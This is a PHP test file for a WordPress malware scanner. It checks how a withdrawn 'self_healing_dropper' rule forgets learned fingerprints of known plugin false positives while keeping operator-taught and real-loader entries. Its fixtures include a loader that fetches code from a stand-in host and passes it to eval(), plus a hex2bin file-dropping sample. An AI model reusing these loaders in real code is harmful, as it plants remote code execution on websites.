<?php
/**
 * Upgrading past a corrected rule forgets what the rule learned from KNOWN
 * false positives, once, and nothing else.
 *
 * v4.39.2's self_healing_dropper matched ordinary files in Elementor,
 * WooCommerce, Wordfence and 16 other plugins. Every critical finding is
 * fingerprinted before the threat policy runs, so after upgrading, the
 * learned store kept flagging 7 of them as
 * SG.Learned.exact.SG.WP.self_healing_dropper, and the findings stayed Active
 * for contain-active to quarantine. So the upgrade forgets them.
 *
 * Round 2 of this fix also forgot and closed anything "the corrected rule no
 * longer flags". Shakaal planted three loaders that v4.39.2 caught and round
 * 2 missed: the wp-config re-injection, var_export() into eval(), and a PHP 8
 * attribute line. He scanned them on 4.39.2 with auto-quarantine off (the
 * default), then upgraded. The upgrade closed all three as not_malware,
 * forgot their fingerprints, and wrote tombstones that would also have hidden
 * a vendor signature shipped later for the same bytes. "The new rule passes
 * it" is only as safe as the new rule.
 *
 * Now:
 *   - only files whose sha256 is on backend/data/withdrawn-false-positives.json
 *     (wordpress.org plugin files) are forgotten, closed or tombstoned;
 *   - a source an operator taught is never touched, including when the scanner
 *     learned it first (round 2: `serverscrub learn` on an auto-learned file
 *     recorded nothing, so the withdrawal removed it -- Shakaal R2-4);
 *   - it runs once per list (Database::runOnce, marker from a hash of the
 *     list). Round 2 re-ran on every upgrade and churned other rules' rows
 *     (R2-5, R2-7).
 *
 * Round 3 (Shakaal R3-3..R3-5):
 *   - the files were read and the rule re-run INSIDE the write transaction:
 *     2,000 findings held the lock 11 s, past the 10 s busy timeout, and a
 *     concurrent scanner insert failed with "database is locked";
 *   - the dry run checked findings against the learned rows the run was about
 *     to forget: "would close 0 ... 7 still flagged", then the run closed 7;
 *     after the run it still reported work a real run would not do;
 *   - an operator teaching an unrelated loader that shared an IOC host with
 *     wordfenceClass.php took that row over but left it on Wordfence's source,
 *     so the whole Wordfence source was kept and 24 Wordfence files flagged.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
define('SG_LEARNED_FILE', $ctx['sandbox'] . '/learned/learned-signatures.json');
define('SG_LEARNED_SEED', $ctx['sandbox'] . '/learned/no-seed.json');
define('SG_WITHDRAWN_FP_FILE', $ctx['sandbox'] . '/learned/withdrawn.json');
require_once $ctx['repo'] . '/backend/lib/RuleWithdrawal.php';

const RULE = 'self_healing_dropper';
@mkdir(dirname(SG_LEARNED_FILE), 0777, true);
copy($ctx['repo'] . '/backend/data/withdrawn-false-positives.json', SG_WITHDRAWN_FP_FILE);

$web = $ctx['sandbox'] . '/home/acct/public_html';
function put_file(string $rel, string $data): string {
    global $web;
    $p = $web . '/' . $rel;
    @mkdir(dirname($p), 0777, true);
    file_put_contents($p, $data);
    return $p;
}
/** Write the store the way another process would: all() caches by mtime. */
function write_learned(array $rows): void {
    static $t = 0;
    file_put_contents(SG_LEARNED_FILE, json_encode($rows));
    touch(SG_LEARNED_FILE, time() + 10 + ++$t);
    clearstatcache(true, SG_LEARNED_FILE);
}
function read_learned(): array {
    return (array) json_decode((string) file_get_contents(SG_LEARNED_FILE), true);
}
function rows_for(string $data, string $from, string $example, string $why = ''): array {
    $sha = hash('sha256', $data);
    $shape = LearnedSignatures::shape($data);
    $base = ['from' => $from, 'example' => $example, 'why' => $why, 'source_sha256' => $sha,
             'source_shape' => hash('sha256', $shape), 'learned_at' => gmdate('c')];
    return [['kind' => 'exact', 'value' => $sha] + $base,
            ['kind' => 'variant', 'value' => hash('sha256', $shape)] + $base];
}
function fixture(string $rel): string {
    global $ctx;
    return (string) gzdecode((string) file_get_contents($ctx['repo'] . '/tests/fixtures/plugin-fp/' . $rel . '.gz'));
}
function tombstoned(string $sha): bool {
    foreach (read_learned() as $r) {
        if (($r['kind'] ?? '') === 'forgotten' && ($r['source_sha256'] ?? '') === $sha) return true;
    }
    return false;
}

$woo   = fixture('woocommerce-11.3.1/includes/emails/class-wc-email.php');
$el    = fixture('elementor-4.4.2/core/files/uploads-manager.php');
$wf    = fixture('wordfence-9.2.0/lib/wfConfig.php');
$known = RuleWithdrawal::knownFalsePositives(RULE);
foreach (['WooCommerce class-wc-email.php' => $woo, 'Elementor uploads-manager.php' => $el,
          'Wordfence wfConfig.php' => $wf] as $what => $d) {
    t_ok(isset($known[hash('sha256', $d)]), "$what is on the shipped known-false-positive list");
}

// On the list:
$wooPath = put_file('wp-content/plugins/woocommerce/includes/emails/class-wc-email.php', $woo);
$elPath  = put_file('wp-content/plugins/elementor/core/files/uploads-manager.php', $el);
$wfPath  = put_file('wp-content/plugins/wordfence/lib/wfConfig.php', $wf);
// Not on the list: a real loader the corrected rule still catches; one it
// does not (hex2bin into a non-.php name, missed by v4.39.2 as well -- the
// R2-1 situation); and a deleted loader.
$loader   = file_get_contents($ctx['repo'] . '/tests/fixtures/self-healing-dropper/a-db-dropin.txt');
$ldPath   = put_file('wp-content/db.php', $loader);
$missed   = "<?php\n// stands in for a loader the corrected rule does not see\n"
          . "\$p = get_option('wp_locale_cache_hex');\n"
          . "file_put_contents(WP_CONTENT_DIR . '/cache/lc.bin', hex2bin(\$p));\n"
          . str_repeat("// padding so the file is learnable\n", 8);
$msPath   = put_file('wp-content/mu-plugins/lc.php', $missed);
$goneData = $loader . "\n// a different copy\n";
$gonePath = $web . '/wp-content/mu-plugins/deleted.php';

t_eq(null, Heuristics::evaluate($msPath, $missed),
     'the "missed loader" case is one the corrected rule passes; otherwise this test proves nothing');

write_learned(array_merge(
    rows_for($woo, 'SG.WP.' . RULE, $wooPath),
    rows_for($woo, 'SG.WP.login_password_capture', $wooPath),     // another rule, same known file
    rows_for($el, 'SG.WP.' . RULE, $elPath),
    rows_for($el, 'operator:uploads-manager.php', $elPath, 'taught by an operator'),
    rows_for($loader, 'SG.WP.' . RULE, $ldPath),
    rows_for($missed, 'SG.WP.' . RULE, $msPath),
    rows_for($goneData, 'SG.WP.' . RULE, $gonePath)
));

// Wordfence: learned by the scanner first, then taught by an operator through
// the real learn() path -- the case that recorded nothing in round 2.
$first = LearnedSignatures::learn($wfPath, 'SG.WP.' . RULE);
t_eq(2, count($first), 'the scanner learns two fingerprints from the Wordfence file');
$taught = LearnedSignatures::learn($wfPath, 'operator:wfConfig.php', 'taught by an operator');
t_eq(2, count($taught),
     'AN OPERATOR TEACHING A FILE THE SCANNER ALREADY LEARNED IS RECORDED: before, this returned 0 and '
   . 'wrote nothing, so the withdrawal treated the rows as the rule\'s and removed them');
$wfRows = array_values(array_filter(read_learned(), fn($r) => ($r['source_sha256'] ?? '') === hash('sha256', $wf)));
t_eq(['operator:wfConfig.php', 'operator:wfConfig.php'], array_column($wfRows, 'from'),
     'and those rows now say an operator taught them');

$ins = function (string $path, string $name) {
    Database::query("INSERT INTO threats (file_path, threat_name, threat_type, severity, status, cpanel_user, detected_at)"
                  . " VALUES (?, ?, 'malware', 'critical', 'active', 'acct', ?)", [$path, $name, time()]);
    return (int) Database::fetchOne('SELECT MAX(id) AS id FROM threats')['id'];
};
$tWoo    = $ins($wooPath, 'SG.Learned.exact.SG.WP.' . RULE);
$tEl     = $ins($elPath, 'SG.WP.' . RULE);
$tLoader = $ins($ldPath, 'SG.WP.' . RULE);
$tMissed = $ins($msPath, 'SG.WP.' . RULE);
$tGone   = $ins($gonePath, 'SG.WP.' . RULE);
$tOther  = $ins($wooPath, 'SG.WP.some_other_rule');
$st = fn(int $id) => Database::fetchOne('SELECT status, action_taken FROM threats WHERE id = ?', [$id]);

// ── Dry run ─────────────────────────────────────────────────────────────────
$before = file_get_contents(SG_LEARNED_FILE);
$dry = RuleWithdrawal::run(RULE, true);
t_eq($before, file_get_contents(SG_LEARNED_FILE), '--dry-run does not write the learned store');
t_eq('active', $st($tWoo)['status'], '--dry-run does not close findings');
t_ok(!Database::onceDone(RuleWithdrawal::marker(RULE)), '--dry-run does not use up the once-marker');
t_eq(4, $dry['learned']['forgotten_rows'], '--dry-run reports what a real run would forget');

// ── The run ─────────────────────────────────────────────────────────────────
$r = RuleWithdrawal::run(RULE);
$l = $r['learned']; $f = $r['findings'];
t_ok(!$r['already_done'], 'the first run does the work');
t_eq($dry['findings'], $f,
     'THE DRY RUN REPORTED WHAT THE RUN DID: it used to check against rows the run forgets, and said '
   . '"would close 0" where the run closed 7');
t_eq($dry['learned'], $l, 'and the same learned counts');
$dryAfter = RuleWithdrawal::run(RULE, true);
t_ok($dryAfter['already_done'], 'a dry run after the real run says this list is done, as a real run would');
t_eq(0, $dryAfter['learned']['forgotten_rows'] + $dryAfter['findings']['closed'],
     'and promises no work a real run would not do');
t_eq(1, $l['forgotten_sources'], 'one source forgotten: the WooCommerce file, the only known file no operator taught');
t_eq(4, $l['forgotten_rows'], 'its four rows: this rule\'s, and another rule\'s fingerprints of the same known file');
t_eq(6, $l['operator_kept'],
     'Elementor (2 rule rows + 2 operator rows) and Wordfence (2 rows the operator took over) are kept whole');

$bySrc = function (string $data): array {
    return array_values(array_filter(LearnedSignatures::all(), fn($x) => ($x['source_sha256'] ?? '') === hash('sha256', $data)));
};
t_eq(0, count($bySrc($woo)), 'nothing learned from the WooCommerce false positive survives');
t_eq(4, count($bySrc($el)), 'an operator taught the Elementor file, so none of its rows is removed, the rule\'s included');
t_eq(2, count($bySrc($wf)), 'the Wordfence rows the operator took over are kept');
t_eq(2, count($bySrc($loader)), 'a loader the rule still catches is still learned');
t_eq(2, count($bySrc($missed)),
     'A LOADER THE CORRECTED RULE MISSES IS STILL LEARNED: it is not on the list, so no rule change can forget it');
t_eq(2, count($bySrc($goneData)), 'a deleted loader is still learned');

t_ok(tombstoned(hash('sha256', $woo)), 'the known false positive is tombstoned, so it is not re-shipped as a seed');
foreach (['the missed loader' => $missed, 'the loader' => $loader, 'the deleted loader' => $goneData,
          'the operator-taught Elementor file' => $el, 'the operator-taught Wordfence file' => $wf] as $what => $d) {
    t_ok(!tombstoned(hash('sha256', $d)),
         "NO TOMBSTONE for $what: a tombstone hides any shipped seed signature for those bytes");
}

t_eq('not_malware', $st($tWoo)['status'], 'the finding on the known false positive is closed');
t_contains((string) $st($tWoo)['action_taken'], 'known self_healing_dropper false positive',
           'and says why, so an operator reading it later is not left guessing');
t_eq('active', $st($tMissed)['status'],
     'THE FINDING ON A LOADER THE CORRECTED RULE MISSES STAYS ACTIVE: round 2 closed it as not_malware');
t_eq('active', $st($tLoader)['status'], 'the loader the rule still catches stays Active');
t_eq('active', $st($tGone)['status'], 'a finding whose file is gone is left alone');
t_eq('active', $st($tEl)['status'], 'a known file an operator still has learned is still flagged and stays Active');
t_eq('active', $st($tOther)['status'], 'another rule\'s finding is not this withdrawal\'s business');
t_eq(['closed' => 1, 'still_flagged' => 1, 'not_on_list' => 2, 'file_gone' => 1], $f,
     'findings: the WooCommerce one closed; Elementor still flagged; the two loaders not on the list; one file gone');

$ev = Database::fetchAll("SELECT description FROM security_events WHERE type = 'rule_withdrawn'");
t_eq(1, count($ev), 'the withdrawal is logged once');
t_contains((string) ($ev[0]['description'] ?? ''), 'forgot 4 learned fingerprint(s)', 'the log says how many were forgotten');

// ── Once per list ───────────────────────────────────────────────────────────
// The scanner re-learns from the WooCommerce file (another rule still fires
// on some of these files). Round 2 forgot those rows again at every upgrade.
write_learned(array_merge(read_learned(), rows_for($woo, 'SG.WP.login_password_capture', $wooPath)));
$r2 = RuleWithdrawal::run(RULE);
t_ok($r2['already_done'], 'a second run (the next upgrade) knows this list was handled');
t_eq(2, count($bySrc($woo)), 'and changes nothing: no forget/re-learn churn of another rule\'s rows at every upgrade');
t_eq(1, count(Database::fetchAll("SELECT id FROM security_events WHERE type = 'rule_withdrawn'")),
     'and logs nothing');

// A new release ships a longer list: a new marker, one more run.
$list = json_decode((string) file_get_contents(SG_WITHDRAWN_FP_FILE), true);
$list[RULE]['files'][] = ['plugin' => 'example', 'version' => '1', 'path' => 'x.php', 'sha256' => str_repeat('ab', 32)];
file_put_contents(SG_WITHDRAWN_FP_FILE, json_encode($list));
t_ok(RuleWithdrawal::marker(RULE) !== $r['marker'], 'a changed list has a new marker');

// An operator teaches an unrelated loader that fetches from a host the
// scanner had also learned from the listed WooCommerce file.
write_learned(array_merge(read_learned(), [['kind' => 'ioc', 'value' => 'shared-host.badcdn.net', 'from' => 'SG.WP.' . RULE,
    'example' => $wooPath, 'why' => '', 'source_sha256' => hash('sha256', $woo), 'learned_at' => gmdate('c')]]));
$realLoader = "<?php
\$c = file_get_contents('https://shared-host.badcdn.net/p.txt');
eval(\$c);
"
            . str_repeat("// padding so the file is learnable\n", 8);
$rlPath = put_file('wp-content/mu-plugins/real-loader.php', $realLoader);
LearnedSignatures::learn($rlPath, 'operator:real-loader.php', 'taught by an operator');
$ioc = array_values(array_filter(read_learned(), fn($x) => ($x['kind'] ?? '') === 'ioc' && ($x['value'] ?? '') === 'shared-host.badcdn.net'));
t_eq([hash('sha256', $realLoader), $rlPath], [$ioc[0]['source_sha256'] ?? null, $ioc[0]['example'] ?? null],
     'AN OPERATOR TAKING OVER A ROW RE-POINTS IT AT THE FILE THEY TAUGHT: left on the false positive\'s source, it '
   . 'kept that whole source and 24 Wordfence files were flagged');
$r3 = RuleWithdrawal::run(RULE);
t_ok(!$r3['already_done'], 'so the release that changes the list runs it once more');
t_eq(2, $r3['learned']['forgotten_rows'], 'and forgets what was re-learned from known files since');
t_eq(0, count($bySrc($woo)),
     'THE OPERATOR\'S TEACH ELSEWHERE DOES NOT PIN THE WOOCOMMERCE FALSE POSITIVE: its rows are forgotten');
t_eq(1, count(array_filter(LearnedSignatures::all(), fn($x) => ($x['value'] ?? '') === 'shared-host.badcdn.net')),
     'and the operator\'s IOC row is kept, now on the loader they taught');
t_ok(RuleWithdrawal::run(RULE)['already_done'], 'and not again after that');

// ── The write lock ──────────────────────────────────────────────────────────
// Reading files and re-running the rule happens in plan(), before runOnce();
// the transaction holds only the UPDATEs, the forgetting and the marker.
$runBody = t_fn_body(file_get_contents($ctx['repo'] . '/backend/lib/RuleWithdrawal.php'), 'run', 'php');
$inTxn = substr($runBody, (int) strpos($runBody, 'Database::runOnce('));
t_ok(strpos($runBody, 'self::plan(') !== false && strpos($runBody, 'self::plan(') < strpos($runBody, 'Database::runOnce('),
     'the plan (file reads, rule checks) is made before the transaction opens');
foreach (['file_get_contents', 'evaluate(', 'ruleFlags', 'match(', 'self::plan('] as $slow) {
    t_ok(strpos($inTxn, $slow) === false,
         "no $slow inside the write transaction: 2,000 of them held the lock past the 10 s busy timeout");
}

// ── Wiring ──────────────────────────────────────────────────────────────────
$sh = file_get_contents($ctx['repo'] . '/install.sh');
t_ok(strpos($sh, 'learned withdraw self_healing_dropper 2>&1') !== false, 'install.sh runs the withdrawal');
preg_match_all('/^_sg_withdraw_learned$/m', $sh, $calls, PREG_OFFSET_CAPTURE);
$calls = array_column($calls[0], 1);
$ca  = strpos($sh, 'contain-active --limit');
$io  = strpos($sh, '# ═══ INSTALL-ONLY SECTIONS');
$end = strpos($sh, 'fi  # ═══ end INSTALL-ONLY SECTIONS');
t_eq(2, count($calls), 'the withdrawal is called on both install paths');
t_ok(isset($calls[0]) && $ca !== false && $io !== false && $calls[0] < $ca && $calls[0] < $io,
     'on install.sh --register-only (what an upgrade runs; update.sh is the old copy) it runs BEFORE '
   . 'contain-active, or the upgrade quarantines Elementor from the learned store before it is cleaned');
t_ok(isset($calls[1]) && $end !== false && $calls[1] > $end,
     'on a full install it runs after the span that copies the CLI in, not before it in silence');
$upd = (string) @file_get_contents($ctx['repo'] . '/update.sh');
t_ok(strpos($upd, 'learned withdraw') === false,
     'update.sh does not carry the step: it runs as the OLD copy and would first act one release late');
$cli = t_code($ctx['repo'] . '/backend/cli/serverscrub.php');
t_ok((bool) preg_match('/^require_once[^\n]*RuleWithdrawal\.php/m', $cli),
     'the CLI requires RuleWithdrawal at the top of the file, as every cron-reachable class must be');
$src = (string) file_get_contents($ctx['repo'] . '/backend/lib/RuleWithdrawal.php');
t_ok(strpos(t_fn_body($src, 'run', 'php'), 'Database::runOnce(') !== false,
     'the withdrawal goes through Database::runOnce(), not a check-marker/do-work/write-marker of its own');
